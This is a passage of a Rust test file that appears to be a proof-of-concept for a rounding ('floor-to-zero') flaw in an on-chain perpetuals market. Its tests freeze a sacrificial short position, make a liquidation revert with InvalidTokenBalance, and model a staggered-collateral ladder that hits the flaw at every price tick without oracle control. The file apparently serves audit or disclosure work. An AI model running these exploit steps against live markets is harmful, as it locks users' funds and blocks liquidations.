    let step5b_err = step5b_res.expect_err(
        "Step 5b: sacrificial $1.05 Short MUST remain frozen with InvalidTokenBalance",
    );
    tracing::info!(
        error = %format!("{step5b_err:?}"),
        "STEP 5b BOUNDED FREEZE CONFIRMED: sacrificial $1.05 Short cannot exit (0x1776); >= $1.00 min_collateral remains stuck"
    );
    assert_invalid_token_balance(&step5b_err, "Step 5b (sacrificial Short close)");

    // ---- Step 6: Privileged MARKET_KEEPER calls market_transfer_in -> sacrificial Short unfreezes & exits ----
    let topup_amount = committed_deficit as u64;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_KEEPER, topup_amount)
        .await?;
    let keeper_usdh_ata = get_associated_token_address(&keeper.payer(), &usdh.address);
    let sig = keeper
        .fund_market(
            store,
            market_token,
            &keeper_usdh_ata,
            topup_amount,
            Some(&usdh.address),
        )
        .await?
        .send()
        .await?;
    tracing::info!(%sig, topup_amount, "STEP 6: MARKET_KEEPER executed market_transfer_in for exact deficit");

    let dummy_before = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_close,
        feth_exit_price_1e18,
        253,
    )
    .await?;
    let dummy_after = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let returned_from_dummy = dummy_after - dummy_before;
    let s_final = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(
        returned_to_user_b,
        returned_from_dummy,
        ?s_final,
        "STEP 6 RECOVERED: sacrificial Short exited ONLY after keeper market_transfer_in"
    );
    assert!(
        returned_from_dummy > 1_000_000,
        "sacrificial Short must return > $1.00 USDH after keeper top-up, got {returned_from_dummy}"
    );
    assert_eq!(
        s_final.deficit(),
        0,
        "short-side deficit must be 0 after exact keeper top-up and final exit"
    );

    Ok(())
}

// ===========================================================================
// Test 3: Realistic sole-position liquidation (col_other == 0) with 0.05%
// order fees, default 0.20% liquidation fee, default 0.50% MCFL, and a
// natural ~9.8% price drop reverts with `InvalidTokenBalance` (`0x1776`).
// ===========================================================================
#[tokio::test]
async fn c06da2_sole_position_liquidation_reverts_invalid_token_balance() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_sole_liq");
    let _enter = span.enter();

    let user = deployment.user_client(Deployment::DEFAULT_USER)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");
    let usdh = deployment.token("USDH").expect("USDH must exist");
    let usdh_vault = keeper.find_market_vault_address(store, &usdh.address);

    // Realistic mainnet-parity fees ONLY (default LiquidationFeeFactor = 0.20%,
    // default MinCollateralFactorForLiquidation = 0.50%).
    configure_mainnet_parity_fees(&keeper, store, market_token).await?;
    ensure_liquidity_seeded(
        &deployment,
        &user,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        market_token,
        &feth.address,
        &usdh.address,
        &usdh_vault,
        300,
    )
    .await?;

    let s0 = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(?s0, "SOLE-LIQ STEP 0: zero-slack short-side state with col_other == 0");
    assert_eq!(s0.collateral_sum_short, 0, "no other position should hold USDH collateral");
    let slack_s0 = (s0.counter_short as u128).saturating_sub(s0.expected_min_short);
    assert!(
        slack_s0 <= 10,
        "market must have near-zero slack (<< floor-to-zero window) on short (USDH) side, got slack={slack_s0}"
    );

    let size_usd: u128 = 105 * MARKET_USD_UNIT / 10; // $10.50 -> 6,999 raw fETH at $1,500
    let col_a: u64 = 1_082_350; // $1.08235 USDH (unprivileged user deposit; rem_col=25,750 at $1,350.00)
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, col_a)
        .await?;
    let (rpc, order_open, pos_a) = user
        .market_increase(store, market_token, false, col_a, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_a = pos_a.expect("sole position address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_open,
        FETH_ENTRY_PRICE_1E18,
        302,
    )
    .await?;

    let pos_state = keeper.position(&pos_a).await?;
    tracing::info!(
        %pos_a,
        collateral = pos_state.state.collateral_amount,
        size_in_usd = pos_state.state.size_in_usd,
        size_in_tokens = pos_state.state.size_in_tokens,
        "SOLE-LIQ STEP 1: opened sole Long position ($1.08235 col, $10.50 size)"
    );

    // Exact uncalibrated round -10.00% drop ($1,500.00 -> $1,350.00):
    // loss = 1,050,000; rem_col = 1,075,750 - 1,050,000 = 25,750 < 52,500 (0.50% MCFL)
    // and < 26,250 (0.05% order + 0.20% liq fee) by 500 < 1,350 -> floor-to-zero!
    let feth_liq_price_1e18: u128 = 1_350_000_000_000_000_000_000; // $1,350.00 exact
    let feth_next_price_1e18: u128 = 1_340_000_000_000_000_000_000; // $1,340.00 exact (outside window)
    tracing::info!(
        feth_entry_price_1e18 = FETH_ENTRY_PRICE_1E18,
        feth_liq_price_1e18,
        feth_next_price_1e18,
        "SOLE-LIQ STEP 2: exact round $1,350.00 (-10.00%) then successive $1,340.00 update"
    );

    let liq_res = liquidate_offline(
        &deployment,
        &keeper,
        oracle,
        store,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &pos_a,
        feth_liq_price_1e18,
        304,
    )
    .await;
    let liq_err = liq_res.expect_err(
        "sole-position PositionCut(Liquidate) MUST revert with InvalidTokenBalance at $1,350",
    );
    tracing::info!(
        error = %format!("{liq_err:?}"),
        "SOLE-LIQ CONFIRMED ($1,350): PositionCut(Liquidate) reverted with InvalidTokenBalance (0x1776)"
    );
    assert_invalid_token_balance(&liq_err, "sole-position PositionCut(Liquidate) at $1,350");

    // Successive price update outside the floor-to-zero window ($1,340.00):
    // Because no deficit was committed on-chain, liquidation clears once price exits the window
    // (contrasting with Test 1 Step 4b where a committed deficit persists across ALL prices).
    liquidate_offline(
        &deployment,
        &keeper,
        oracle,
        store,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &pos_a,
        feth_next_price_1e18,
        306,
    )
    .await?;
    tracing::info!(
        "SOLE-LIQ STEP 3 ($1,340): liquidation succeeded once price exited window (confirming window-scoped vs. committed persistence)"
    );

    Ok(())
}

// ===========================================================================
// Test 4 (Arithmetic Model): Analytical hit-frequency model across uncalibrated
// Chainlink price ticks, corroborated by the 3 real on-chain closes at differing
// collateral amounts in Test 1.
// ===========================================================================
#[test]
fn c06da2_arithmetic_window_hit_frequency_model() {
    // Evaluate exact floor-to-zero condition: 0 < (cost - rem_col) < pnl_p / out_p
    // across 1,000 uncalibrated $0.01-granularity prices for BTC/USD[WBTC-USDC]
    // (WBTC 8 dec @ $90,000 => window = 900 raw USDC) and fETH/USDH ($1,350 => 1,350 raw USDH).
    struct Case {
        name: &'static str,
        window_raw: u128,
        fee_bps: u128,
        size_usd: u128,
    }
    let cases = [
        Case { name: "fETH/USDH $10 @ 5bps", window_raw: 1_350, fee_bps: 5, size_usd: 10 },
        Case { name: "fETH/USDH $50 @ 5bps", window_raw: 1_350, fee_bps: 5, size_usd: 50 },
        Case { name: "BTC/USDC $10 @ 5bps", window_raw: 900, fee_bps: 5, size_usd: 10 },
        Case { name: "BTC/USDC $50 @ 5bps", window_raw: 900, fee_bps: 5, size_usd: 50 },
        Case { name: "BTC/USDC $100 @ 7bps", window_raw: 900, fee_bps: 7, size_usd: 100 },
    ];
    for c in &cases {
        let close_fee_raw = c.size_usd * 1_000_000 * c.fee_bps / 10_000;
        // Over uniform residual rem_col in [0, close_fee_raw) for insolvent/near-insolvent closes:
        let hits = (0..close_fee_raw)
            .filter(|&rem| {
                let delta = close_fee_raw - rem;
                delta > 0 && delta < c.window_raw
            })
            .count();
        let pct = (hits as f64) * 100.0 / (close_fee_raw as f64);
        println!(
            "[c06da2_freq] {}: window={} raw, close_fee={} raw => single-close hit_rate={:.2}% ({}/{})",
            c.name, c.window_raw, close_fee_raw, pct, hits, close_fee_raw
        );
        assert!(hits > 0);
    }

    // Unprivileged staggered-collateral ladder on BTC/USD[WBTC-USDC] ($90,000 -> $81,000..$81,010,
    // 1,000 uncalibrated $0.01 ticks): 10 positions spaced by 800 raw USDC (< 900 window) on a
    // $10.50 Long (11,666 raw WBTC) achieve 100.0% hit rate with ZERO oracle control.
    let window_btc: u128 = 900;
    let close_fee_btc: u128 = 5_250; // 0.05% of $10.50
    let step: u128 = 800; // < 900 window
    let ladder_rungs: Vec<u128> = (0..12).map(|i| 1_054_500 + i * step).collect();
    let mut ladder_hits = 0usize;
    let total_ticks = 1_000usize;
    for tick in 0..total_ticks {
        // Uncalibrated loss spanning 8,000 raw USDC ($0.008) across 1,000 ticks
        let loss_raw = 1_050_000 + (tick as u128) * 8;
        let hit = ladder_rungs.iter().any(|&col| {
            if col >= loss_raw {
                let rem = col - loss_raw;
                rem < close_fee_btc && (close_fee_btc - rem) < window_btc
            } else {
                false
            }
        });
        if hit {
            ladder_hits += 1;
        }
    }
    println!(
        "[c06da2_freq] BTC/USDC unprivileged 12-rung ladder (step=800 < 900): {}/{} ticks hit ({:.1}%)",
        ladder_hits,
        total_ticks,
        (ladder_hits as f64) * 100.0 / (total_ticks as f64)
    );
    assert_eq!(ladder_hits, total_ticks, "staggered ladder must hit 100% of uncalibrated ticks");
}
